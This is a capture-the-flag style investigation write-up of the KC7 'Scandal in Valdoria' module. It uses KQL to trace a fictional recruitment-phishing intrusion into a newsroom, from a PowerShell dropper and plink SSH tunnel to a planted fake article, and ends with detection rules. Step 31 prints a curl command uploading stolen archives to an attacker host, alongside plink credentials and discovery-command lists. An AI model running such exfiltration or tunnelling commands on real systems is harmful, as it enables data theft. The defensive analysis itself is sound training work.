# A Scandal in Valdoria: A Political Mystery

KC7, Security Analyst I, module 03
Tables used: `Employees`, `Email`, `OutboundNetworkEvents`, `InboundNetworkEvents`, `PassiveDns`, `AuthenticationEvents`, `ProcessEvents`, `FileCreationEvents`
Sentinel equivalents: `IdentityInfo`, `EmailEvents`, `DeviceNetworkEvents`, `DnsEvents`, `SigninLogs`, `DeviceProcessEvents`, `DeviceFileEvents`
Time spent: about 1.5 hours
Queries: 31
Difficulty: easy, but long

---

## The brief

The Valdorian Times, a news organisation, suspects something is wrong. No specifics. This is the first module in the path with endpoint telemetry, which means for the first time I can see what ran, not just what was clicked.

---

## How I thought about it before querying

A newsroom is not a normal enterprise target. The asset is not data, it is credibility, and the highest value action is not stealing something, it is getting something published. So before I opened a table I wrote down the two outcomes I would be hunting for:

1. **Theft.** Sources, unpublished drafts, correspondence. That would look like collection and exfil.
2. **Insertion.** Attacker content entering the editorial pipeline and coming out the other end as journalism. That would look like a file arriving from outside, being renamed to something internal, and being emailed to whoever sends things to print.

The second one is the interesting hypothesis, and it is the one most people would miss because they spend the whole investigation looking for exfil. If I only hunt for data leaving, I will find the small part of this operation and miss the point of it.

Second thought: to get something published you do not need the editor-in-chief. You need whoever has just enough access to move a file to the next stage. In a newsroom that is an intern or a printer. Low privilege, high placement. I made a note to look at the bottom of the org chart, not just the top, which is the opposite of my instinct from the Rap Beef module.

Third: recruitment is the natural lure for a news organisation. Journalists move jobs constantly and freelancers are always looking. A job offer email is background noise, which is exactly what makes it effective.

My plan: baseline the org, find the recruitment infrastructure, prove delivery and execution on each victim, then follow the file rather than the attacker.

---

## Step 1: schema first

```kql
Employees
| take 10
```

New tables in this module, so I look before I leap. `ProcessEvents` gives me `parent_process_name`, `process_name`, `process_commandline`. `FileCreationEvents` gives me `filename`, `sha256`, `process_name`. The command line field is where the actual intent lives, and it is the reason this module is a step up from the previous two.

---

## Step 2: how big is the target

```kql
Employees
| count
```

**Finding:** 100 employees.

This number is a denominator, and denominators matter. A phishing campaign that hits 100 out of 100 people is a mass blast. One that hits 2 out of 100 is targeted. Same email, completely different incident, completely different response. I want this number before I count recipients.

---

## Step 3: who controls publication

```kql
Employees
| where role == "Editorial Director"
```

**Finding:** Nene Leaks, `nene_leaks@valdoriantimes.news`.

MITRE: T1591, Gather Victim Org Information.

I am mapping the editorial chain the same way the attacker would. Who decides, who prepares, who prints. Keep this list, because the end of the investigation is going to run straight through it.

---

## Step 4: baseline the director's mail volume

```kql
Email
| where recipient == "nene_leaks@valdoriantimes.news"
| count
```

**Finding:** 18 emails.

A baseline, not a finding. If I later see 200 messages to this person in a day, I need to know that 18 is normal. Volume without a baseline is just a number.

---

## Step 5: is there a mass campaign

```kql
Email
| where sender has "weprinturstuff.com"
| distinct sender
| count
```

**Finding:** 100 unique senders from `weprinturstuff.com`.

100 senders against 100 employees. That is a bulk operation using a fresh sender address per message, which is a deliberate attempt to dodge sender reputation and per-sender rate limits.

MITRE: T1566.002.

This is a good example of why counting before reading pays. Reading individual messages would have taken an hour and told me less than this one number. The pattern is in the aggregate, not in any single email.

I note it and move on. Bulk noise is not the same as the targeted compromise, and I do not want to spend my time on the loud thing.

---

## Step 6: identity to IP pivot

```kql
Employees
| where name contains "Lois Lane"
```

**Finding:** internal IP `10.10.0.22`.

Network tables have no usernames. This is the pivot I will repeat for every victim in this investigation.

---

## Step 7: how much web activity is normal for one host

```kql
OutboundNetworkEvents
| where src_ip == "10.10.0.22"
| distinct url
| count
```

**Finding:** 62 unique URLs.

Another baseline. Sixty two distinct destinations tells me what a normal browsing profile looks like here, so that when I see a host talking to one domain repeatedly I can recognise it as abnormal. Beaconing hides inside volume unless you know the volume.

---

## Step 8: map the recruitment infrastructure

Here I test my lure hypothesis directly against passive DNS rather than waiting for an email to confirm it.

```kql
PassiveDns
| where domain contains "hire"
| distinct domain
```

**Finding:** six distinct `hire` themed domains, including `jobhire.org`, `hire-recruit.org`, `hirerecruit.com`.

MITRE: T1583.001, Acquire Infrastructure: Domains.

Six variants of one theme is a campaign with redundancy built in. Actors register multiples because domains get blocked, and because different waves of the same operation use different hosts. Enumerating them upfront means I hunt all six at once instead of discovering them one at a time over three hours.

Drop the `| count` if you want the list rather than the number. The repo version ends in `count`, which answers "how many" and hides "which ones." I run it both ways.

---

## Step 9: resolve the primary domain

```kql
PassiveDns
| where domain == "jobhire.org"
| distinct ip
```

**Finding:** `191.7.248.112`.

Now I have an address to pivot from and to block, and a second axis to hunt on besides the domain name.

---

## Step 10: group scoping with a dynamic set

```kql
let mary_ips =
    Employees
    | where name has "Mary"
    | distinct ip_addr;
OutboundNetworkEvents
| where src_ip in (mary_ips)
| count
```

**Finding:** 58 events.

This is a technique query rather than a finding, and it is worth keeping. Building the filter from the identity table instead of hardcoding IPs means the query survives staff changes and works for any group. Swap "Mary" for a department, a role, or a hostname pattern and the same shape scopes an entire population.

---

## Step 11: same pattern against auth

```kql
let mary_users =
    Employees
    | where name has "Mary"
    | distinct username;
AuthenticationEvents
| where username in (mary_users)
| count
```

**Finding:** 70 authentication events.

Same idea, different key. `ip_addr` for network, `username` for auth, `email_addr` for mail. Knowing which key joins to which table is most of what makes KQL fast to write.

---

## Step 12: who is at the bottom of the chain

This is the query that follows my opening hypothesis about low privilege, high placement.

```kql
Employees
| where role contains "Editorial intern"
```

**Finding:** Ronnie McLovin, hired 2024-01-02.

Hired eight days before the campaign starts. I flag that immediately, with a caveat to myself: a new hire is not evidence of an insider. New staff are also the most phishable people in any organisation because they do not yet know what normal looks like and they are keen to be helpful. Both readings are live at this point and I do not get to pick one yet.

By the end of the investigation the answer is clear: he is a victim, not a plant. But writing down both possibilities is what stopped me from accusing an intern in a draft report.

---

## Step 13: the lure to the senior editor

```kql
Email
| where sender == "newspaper_jobs@gmail.com"
    and recipient == "sonia_gose@valdoriantimes.news"
```

**Finding:**
- Timestamp `2024-01-05T09:42:05Z`
- Recipient Sonia Gose, Senior Editor
- URL `https://promotionrecruit.com/published/Valdorian_Times_Editorial_Offer_Letter.docx`

MITRE: T1566.002.

Three things I read out of this row. A free webmail sender for a professional recruitment approach is a tell. The document filename contains the target organisation's name, which means it was built for this victim rather than sprayed. And the URL path says `published`, which is the same path structure I saw in the Rap Beef phishing URL. Different modules, similar attacker habits, worth noticing.

The lure is a job offer to a senior editor. Exactly the pretext I predicted, and plausible enough that clicking it is not a careless act.

---

## Step 14: did she download it

```kql
OutboundNetworkEvents
| where url contains "https://promotionrecruit.com/published/Valdorian_Times_Editorial_Offer_Letter.docx"
    and src_ip == "10.10.0.3"
```

**Finding:** `2024-01-05T10:23:17Z`, from Sonia's workstation IP.

Forty one minutes and twelve seconds from email arrival to download. That is a normal human reading their inbox, not an automated sandbox detonation. Useful distinction, because automated clicks by security tooling look like compromises and are not.

MITRE: T1204.002.

---

## Step 15: did it land on disk

A download in a network log is a transfer. A file creation event is an artefact on an endpoint, with a path and a hash. Those are different qualities of evidence and I want both.

```kql
FileCreationEvents
| where hostname == "UL0M-MACHINE"
    and filename == "Valdorian_Times_Editorial_Offer_Letter.docx"
```

**Finding:**
- Path `C:\Users\sogose\Downloads\Valdorian_Times_Editorial_Offer_Letter.docx`
- Written `2024-01-05T10:24:04Z`
- SHA256 `60b854332e393a6a2f0015383969c3ac705126a6b7829b762057a3994967a61f`

47 seconds after the network event. Consistent with a browser writing the file after the user confirms the download.

The hash goes into my ledger and to VirusTotal. The path goes into the containment instructions. This is the row that makes the finding real rather than inferred.

---

## Step 16: what came with it

Lure documents rarely work alone. I go looking for the second stage in the same minute, on the same host, because that is where it will be.

```kql
FileCreationEvents
| where hostname == "UL0M-MACHINE"
    and filename contains ".ps1"
```

**Finding:**
- `hacktivist_manifesto.ps1`
- Written `2024-01-05T10:24:32Z`, 28 seconds after the document
- Purpose: launch `plink.exe` for tunnelling
- Contains the attacker taunt `lol ur bout 2 get pwnd`

MITRE: T1059.001.

28 seconds is machine time, not human time. That gap is the strongest evidence in the whole chain that the document executed code rather than just being read. A user opening a Word file does not produce a PowerShell script half a minute later.

The taunt tells me something about the actor too. This is a hacktivist with an audience in mind, not a quiet criminal operation. That shapes what I expect next: noise, statements, and something intended to be seen.

---

## Step 17: did the script run

A script on disk is a threat. A script executing is an incident.

```kql
ProcessEvents
| where hostname == "UL0M-MACHINE"
    and process_commandline contains "hacktivist_manifesto.ps1"
```

**Finding:** three processes spawned from the script, execution policy set to Bypass, and a scheduled task created for persistence.

MITRE: T1059.001 for execution, T1053.005 for the scheduled task.

On the Bypass flag: the repo maps it to T1562, Impair Defenses. I disagree and I would say so in review. Execution policy is not a security boundary and bypassing it does not turn off a security product. T1562.001 belongs here only if AMSI, script block logging or AV actually got disabled, which I cannot show from this data. Overstating defence evasion in a report makes your coverage assessment wrong later.

The scheduled task is the part that matters for response. Killing the process is not enough. Whatever gets rebuilt at next logon has to be removed too.

---

## Step 18: how are they getting back in

```kql
ProcessEvents
| where hostname == "UL0M-MACHINE"
    and process_commandline contains "plink.exe"
```

**Finding:**
- C2 `136.130.190.181`
- Username `$had0w`
- Password `thruthW!llS3tUfree`, hardcoded on the command line
- `2024-01-06T02:39:35Z`

MITRE: T1572, Protocol Tunneling.

`plink.exe` is the PuTTY command line SSH client. Legitimate binary, abused to build an encrypted tunnel that most perimeter controls will not inspect. Its appearance on a senior editor's workstation is close to a certain indicator, because there is no editorial workflow that needs an SSH client.

The hardcoded password is an operator mistake and it is my best fingerprint. Credentials get reused across victims and campaigns far more often than infrastructure does. I will hunt this string on every host and in every archive command from here on.

On the 02:39 timestamp: I record it as UTC and I do not conclude anything about the attacker's working hours until I have normalised to both the victim's and the suspected actor's local time. "Attacked at 2am" is a fact about the log, not about the person.

Sixteen hours and fifteen minutes between the script landing and the tunnel appearing. That gap is worth noting. It suggests the operator came back later rather than working continuously, which is a hands-on-keyboard pattern rather than a fully automated one.

---

## Step 19: what did they do once inside

```kql
ProcessEvents
| where hostname == "UL0M-MACHINE"
| where process_commandline has_any (
    "whoami", "hostname", "ipconfig", "systeminfo", "tasklist",
    "net user", "net localgroup", "arp", "route print",
    "nslookup", "ping", "quser"
)
```

**Finding:** five discovery commands, starting with `whoami`.

MITRE: T1033 for user discovery, T1018 for the neighbour discovery via `arp` and `ping`.

I keep this command list as a reusable block for the rest of the investigation. Two reasons. It saves typing, and running the identical set on every compromised host lets me compare playbooks directly. If host B shows the same five commands in the same order as host A, that is behavioural evidence of one operator, which is stronger than shared infrastructure.

The sequence matters more than the presence. `whoami` first is orientation. Everything after it is the operator deciding what to do next.

---

## Step 20: is there a second campaign

Single-victim incidents are simpler than they usually are. I check for parallel waves before I assume I have finished scoping.

```kql
Email
| where sender == "valdorias_best_recruiter@gmail.com"
| count
```

**Finding:** 18 emails from a second attacker webmail address.

MITRE: T1566.002.

Two senders, same recruitment theme. This is one operation with redundancy, and it means my containment list is not complete yet.

---

## Step 21: who else got hooked

```kql
let ronnie_mclovin_email =
    Employees
    | where name == "Ronnie McLovin"
    | distinct email_addr;
Email
| where sender == "valdorias_best_recruiter@gmail.com"
    and recipient in (ronnie_mclovin_email)
```

**Finding:**
- `2024-01-10T08:48:16Z`
- Subject `[EXTERNAL] Breaking News: We're Hiring! Apply Now for Reporter Roles`
- Domain `promotionrecruit.org`

The intern from step 12. Note the sender domain is `.org` this time while Sonia's was `.com`. Same theme, different TLD, which is exactly why I enumerated all six domains back in step 8 instead of blocking one.

The subject line is aimed at a junior reporter, not a senior editor. The actor tailored the pretext to the seniority of the target. That is a level of care worth recording, because it tells you the targeting was deliberate.

---

## Step 22: did he download it

```kql
OutboundNetworkEvents
| where url contains "https://promotionrecruit.org/share/Editorial_J0b_Openings_2024.docx"
    and src_ip == "10.10.0.19"
```

**Finding:** `2024-01-10T08:55:07Z`. Six minutes and 51 seconds after the email arrived.

Compare that with Sonia's 41 minutes. The intern clicked faster. Not a moral judgement, just a data point that supports the "new staff do not know what normal looks like" reading from step 12.

Also look at the filename: `Editorial_J0b_Openings_2024.docx`. That is a zero in place of the letter o. Masquerading, T1036, and a small deliberate touch meant to survive a casual glance.

---

## Step 23: confirm it landed

```kql
FileCreationEvents
| where filename == "Editorial_J0b_Openings_2024.docx"
    and hostname == "A37A-DESKTOP"
```

**Finding:** written `2024-01-10T08:55:17Z`, ten seconds after the network event.

Two compromised endpoints, four days and 22 hours apart. This is now a multi-host incident and both machines need parallel containment, not sequential.

---

## Step 24: same tooling on the second host

This is the attribution query. Same tool plus same credentials on a different machine is much stronger evidence of one actor than two hosts sharing a domain.

```kql
ProcessEvents
| where hostname == "A37A-DESKTOP"
    and process_commandline contains "plink"
| project timestamp, hostname, username, process_name, process_commandline
| order by timestamp asc
```

**Finding:**
- C2 `168.57.191.100`, different from Sonia's
- Username `$had0w`, identical
- Password `thruthW!llS3tUfree`, identical

MITRE: T1572.

Fix applied here: the repo version of this query defines `let timestamp_plink = ...` and then stops. A `let` statement on its own is not a query, it produces no result set. You need a final tabular expression after it. I rewrote it as a straight filter and projection, which is all this step needed.

The finding is the interesting part. Different C2 addresses per victim, identical credentials across both. That is deliberate infrastructure separation with lazy credential hygiene, and it is a very common real world pattern. It also means blocking one C2 IP does not contain the incident, while hunting the password string finds every beachhead.

---

## Step 25: same discovery pattern on host two

```kql
ProcessEvents
| where hostname == "A37A-DESKTOP"
| where process_commandline has_any (
    "whoami", "hostname", "ipconfig", "systeminfo", "tasklist",
    "net user", "net localgroup", "arp", "route print",
    "nslookup", "ping", "quser"
)
```

**Finding:** five discovery commands, matching the pattern on Sonia's machine.

Same command set, same count, same order. Combined with the credential reuse, I am now comfortable calling this a single operator with a fixed playbook rather than two unrelated compromises. That conclusion goes in the report with the evidence attached, not as an assertion.

---

## Step 26: the payload is not data, it is a story

This is where my opening hypothesis pays off. If I had spent the whole investigation hunting exfil I would have missed the actual objective.

```kql
OutboundNetworkEvents
| where url contains "fakestory.docx"
    and src_ip == "10.10.0.19"
```

**Finding:** `https://hire-recruit.org/files/fakescandal/2024/fakestory.docx` fetched to the intern's workstation.

Read that path. `fakescandal`. The actor is not even hiding the intent from anyone who reads the URL.

MITRE: the repo maps this to T1491. I lead with T1565.001, Stored Data Manipulation, and keep T1491.001 alongside it. Defacement is about altering what a system displays. Inserting forged content into a legitimate publication pipeline is data manipulation, and the distinction matters because the detection is different: you are looking for content entering a workflow, not for a homepage changing.

---

## Step 27: confirm the story landed

```kql
FileCreationEvents
| where filename == "fakestory.docx"
    and hostname == "A37A-DESKTOP"
```

**Finding:**
- `2024-01-31T09:47:51Z`
- SHA256 `5f8a7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f`

Twenty one days after the intern was compromised. The actor sat on access for three weeks before delivering the payload. That is patience, and patience means the timing of publication mattered to them.

---

## Step 28: follow it into the pipeline

This is the most important query in the investigation, and it is an email query, not a malware query.

```kql
Email
| where sender == "ronnie_mclovin@valdoriantimes.news"
    and recipient == "clark_kent@valdoriantimes.news"
```

**Finding:**
- File renamed to `OpEdFinal_to_print.docx` at `2024-01-31T10:26:20Z`
- Emailed to the printer at `2024-01-31T11:11:12Z`
- 44 minutes and 52 seconds between rename and send
- Subject line references `hirerecruit.com`, an attacker domain leaked into the metadata

The chain is now complete: attacker infrastructure, intern's endpoint, renamed to match internal convention, sent through the normal editorial channel to the person who puts things on paper.

Three details worth their own lines in a report.

The rename is the tradecraft. `OpEdFinal_to_print.docx` is designed to look like it belongs. Nobody questions a file with "Final" in the name arriving from a colleague.

The 44 minute gap is human. Somebody reviewed and packaged the article. Automated tooling does not pause for three quarters of an hour.

The leaked domain in the subject is the mistake that would have caught this earlier. An internal email referencing an external recruitment domain in its subject is a detection rule waiting to be written, and it would have fired before publication.

---

## Step 29: reconstruct a specific session

```kql
ProcessEvents
| where timestamp between (datetime(2024-01-21 07:00:00) .. datetime(2024-01-21 12:00:00))
    and hostname == "A37A-DESKTOP"
| order by timestamp asc
```

**Finding:** two commands in that window.

Narrow windows with chronological ordering are how you turn a pile of events into a narrative. Two commands in five hours also tells you something useful: this was not continuous access. The operator dropped in, did something specific, and left. That is consistent with the three week gap before the payload.

---

## Step 30: what did they take

Now I hunt the theft, having already found the insertion.

```kql
ProcessEvents
| where timestamp >= datetime(2024-01-31T10:26:20.000Z)
    and hostname == "A37A-DESKTOP"
```

**Finding:**
- `DankMemes.7z`
- `MyStolenDataFromDocuments.7z`
- `MyStolenDataFromDesktop.7z`
- Archive password `thruthW!llS3tUfree`

MITRE: T1005 for collection from the local system, T1560.001 for archiving via a utility.

The archive password is the SSH password. Third appearance of the same string across tunnelling, and now staging. That is as close to a signature as this actor gives me, and it is a better hunt key than any of their IPs.

The meme archive is a genuine oddity and I would record it rather than dismiss it. Either the operator staged their own working files on the victim host, or they took something that was already there. Either way it is a fingerprint, and unusual filenames are exactly what retro-hunts should look for.

---

## Step 31: prove it left

```kql
ProcessEvents
| where process_commandline contains "hirejob.com"
```

**Finding:**

```
curl -F "file=@C:\Users\romclovin\Documents\*.7z" https://hirejob.com/exfil_processor/upload.php
```

MITRE: T1567, Exfiltration Over Web Service. If the upload destination is the same host that served C2, T1041 is the tighter mapping. Here the exfil host is distinct, so T1567 stands.

`curl` with `-F` is a multipart form upload. It is a legitimate tool doing exactly what it was built to do, which is why filename-based detection is weak and command-line-based detection is strong. The signal is not `curl.exe`, it is `curl.exe` plus `-F` plus a wildcard archive path plus an external URL.

Note also that the exfil domain is a fourth naming variant, `hirejob.com`, on top of the six from step 8. The actor's infrastructure keeps expanding as the investigation goes, which is normal and is why the indicator list is never final until the incident closes.

---

## Timeline

| Time (UTC) | Event |
|---|---|
| 2024-01-02 | Ronnie McLovin hired as Editorial Intern |
| 2024-01-05T09:42:05Z | Job offer phishing sent to Sonia Gose |
| 2024-01-05T10:23:17Z | Sonia downloads the lure document (41m 12s later) |
| 2024-01-05T10:24:04Z | Document written to disk |
| 2024-01-05T10:24:32Z | `hacktivist_manifesto.ps1` dropped (28s later) |
| 2024-01-06T02:39:35Z | `plink.exe` tunnel to `136.130.190.181` (16h 15m later) |
| 2024-01-10T08:48:16Z | Second phishing wave reaches Ronnie McLovin |
| 2024-01-10T08:55:07Z | Ronnie downloads the lure (6m 51s later) |
| 2024-01-10T08:55:17Z | Second endpoint compromised |
| 2024-01-21 | Short operator session on Ronnie's host |
| 2024-01-31T09:47:51Z | `fakestory.docx` delivered |
| 2024-01-31T10:26:20Z | Renamed to `OpEdFinal_to_print.docx` (38m 29s later) |
| 2024-01-31T11:11:12Z | Emailed to Clark Kent for printing (44m 52s later) |
| After 10:26:20Z | Documents and Desktop archived with the reused password |
| Same session | `curl` upload to `hirejob.com` |

Twenty six days from first compromise to publication attempt. Two victims, two C2 servers, one password.

---

## Indicators

| Indicator | Value | Type |
|---|---|---|
| Victim 1 | Sonia Gose, Senior Editor | Identity |
| Host 1 | `UL0M-MACHINE`, `10.10.0.3` | Host |
| Victim 2 | Ronnie McLovin, Editorial Intern | Identity |
| Host 2 | `A37A-DESKTOP`, `10.10.0.19` | Host |
| Editorial Director | Nene Leaks | Identity (target mapping) |
| Printer | Clark Kent | Identity (publication chain) |
| Sender 1 | `newspaper_jobs@gmail.com` | Email |
| Sender 2 | `valdorias_best_recruiter@gmail.com` | Email |
| Bulk campaign domain | `weprinturstuff.com`, 100 senders | Email |
| Lure 1 | `Valdorian_Times_Editorial_Offer_Letter.docx` | File |
| Lure 1 SHA256 | `60b854332e393a6a2f0015383969c3ac705126a6b7829b762057a3994967a61f` | Hash |
| Lure 2 | `Editorial_J0b_Openings_2024.docx` | File |
| Backdoor | `hacktivist_manifesto.ps1` | File |
| Tunnel tool | `plink.exe` | Tool |
| C2 (Sonia) | `136.130.190.181` | Network |
| C2 (Ronnie) | `168.57.191.100` | Network |
| Operator username | `$had0w` | Credential |
| Operator password | `thruthW!llS3tUfree` | Credential, reused 3x |
| Influence payload | `fakestory.docx` | File |
| Payload SHA256 | `5f8a7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f` | Hash |
| Renamed payload | `OpEdFinal_to_print.docx` | File |
| Exfil domain | `hirejob.com` | Domain |
| Exfil endpoint | `/exfil_processor/upload.php` | URL |
| Campaign domains | `promotionrecruit.com`, `promotionrecruit.org`, `hire-recruit.org`, `hirerecruit.com`, `jobhire.org`, `hirejob.com` | Domain |
| Hosting IP | `191.7.248.112` | Network |
| Archives | `MyStolenDataFromDocuments.7z`, `MyStolenDataFromDesktop.7z`, `DankMemes.7z` | File |

---

## Detections I would ship

**1. plink with credentials on the command line.** Near zero false positives in a newsroom.

```kql
ProcessEvents
| where process_name =~ "plink.exe"
| where process_commandline has_any ("-pw", "-ssh", "-R ", "-L ")
```

**2. Document then script inside two minutes.** This is the 28 second gap, turned into a rule.

```kql
let docs = FileCreationEvents
| where filename endswith ".docx"
| project docTime = timestamp, hostname, doc = filename;
FileCreationEvents
| where filename endswith ".ps1"
| join kind=inner docs on hostname
| where timestamp between (docTime .. (docTime + 2m))
```

**3. Internal mail referencing external recruitment infrastructure.** This one fires before publication.

```kql
Email
| where sender endswith "@valdoriantimes.news"
| where subject has_any ("hirerecruit", "promotionrecruit", "jobhire", "hirejob")
```

**4. Discovery burst.** Five or more distinct discovery commands from one host in ten minutes.

**5. Archive utility with a password, followed by curl.** Chain the two and the false positive rate collapses.

**6. Editorial integrity control, not a SIEM rule.** Any file arriving from outside the organisation and entering the print pipeline needs a second pair of eyes on provenance. The technical controls all failed here at the point where a renamed file looked internal. That is a process gap and it needs a process fix.

---

## Root cause and recommendations

Root cause: a recruitment-themed lure against a sector where recruitment mail is routine, followed by an editorial process that trusts filenames and colleague sender addresses.

1. Block script execution from user-writable paths. `Downloads` has no business launching PowerShell.
2. Alert on `plink.exe`, `ps1` drops, and scheduled task creation on non-IT endpoints.
3. Treat external webmail senders offering jobs as high risk, and verify through the organisation's real careers channel.
4. Provenance check before print. Where did this file come from, who wrote it, and can I confirm it with them by voice.
5. Hunt the password string across the estate. Credential reuse is the fastest way to find every beachhead this operator has.
6. Onboard new staff with phishing awareness on day one, not day ninety. The intern clicked in under seven minutes.

---

## Things I got wrong

I spent the first third of this investigation looking for data theft because that is what I expect from an intrusion. The theft is real but it is the smaller half. The objective was publication, and I only found it when I went looking for a file moving toward the printer instead of data moving toward the internet. Writing the two-outcome hypothesis at the start is what eventually pulled me back to it.

I also nearly wrote "possible insider" against the intern based on his hire date. He was a victim. A recent hire date is a risk factor, not evidence of intent, and I am glad I made myself test it before typing it.

---

References: KC7 Cyber, A Scandal in Valdoria module. [MITRE T1566.002](https://attack.mitre.org/techniques/T1566/002/), [T1059.001](https://attack.mitre.org/techniques/T1059/001/), [T1572](https://attack.mitre.org/techniques/T1572/), [T1567](https://attack.mitre.org/techniques/T1567/). Query reference collection: [mohsinnazir967/kc7-kql-queries](https://github.com/mohsinnazir967/kc7-kql-queries).
